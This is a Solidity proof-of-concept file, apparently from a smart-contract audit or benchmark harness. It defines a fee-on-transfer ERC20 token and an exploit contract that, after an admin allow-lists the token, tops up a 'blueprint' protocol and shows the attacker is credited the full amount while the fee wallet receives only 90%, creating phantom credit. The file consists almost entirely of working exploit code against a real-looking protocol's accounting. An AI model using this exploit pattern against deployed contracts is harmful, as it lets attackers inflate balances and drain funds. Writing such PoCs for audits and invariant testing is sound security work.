// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract FeeToken_9020_L11b1_r2 is IERC20 {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    uint256 private _totalSupply;

    string public constant name = "FeeToken";
    string public constant symbol = "FEE";
    uint8 public constant decimals = 18;

    function mint(address to, uint256 amount) public {
        _balances[to] += amount;
        _totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function totalSupply() public view override returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address account) public view override returns (uint256) {
        return _balances[account];
    }

    function allowance(address owner, address spender) public view override returns (uint256) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint256 amount) public override returns (bool) {
        _allowances[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address recipient, uint256 amount) public override returns (bool) {
        _transfer(msg.sender, recipient, amount);
        return true;
    }

    // fee-on-transfer: only 90% reaches the recipient, 10% is diverted
    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        require(_allowances[sender][msg.sender] >= amount, "allowance");
        _allowances[sender][msg.sender] -= amount;
        uint256 fee = amount / 10;
        _transfer(sender, recipient, amount - fee);
        _transfer(sender, address(0xdead), fee);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(_balances[from] >= amount, "balance");
        _balances[from] -= amount;
        _balances[to] += amount;
        emit Transfer(from, to, amount);
    }
}

contract Exploit_9020_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        FeeToken_9020_L11b1_r2 feeToken = new FeeToken_9020_L11b1_r2();
        _measureToken(address(feeToken));

        // Admin must allow-list the token because userTopUp checks paymentAddressEnableMp.
        blueprint.addPaymentAddress(address(feeToken));

        uint256 amount = 1_000_000e18;
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        _victim(feeWallet);

        feeToken.mint(attacker, amount);

        vm.startPrank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(feeToken), amount);
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 received = feeToken.balanceOf(feeWallet);

        // Invariant: internal credit must never exceed tokens actually collected.
        // The attacker is credited the full 1,000,000e18 while the fee wallet only
        // ever received 900,000e18 -> 100,000e18 of phantom credit created for free.
        assertEq(credited, amount, "expected full credit");
        assertEq(received, amount - amount / 10, "expected fee-on-transfer skim");
        assertGt(credited, received, "credit exceeds funds collected");

        uint256 phantomCredit = credited - received;
        assertTrue(phantomCredit > 0, "no accounting inflation");
        _impact("broken_invariant", 1);
        _impact("accounting_inflation", phantomCredit);
    }
}

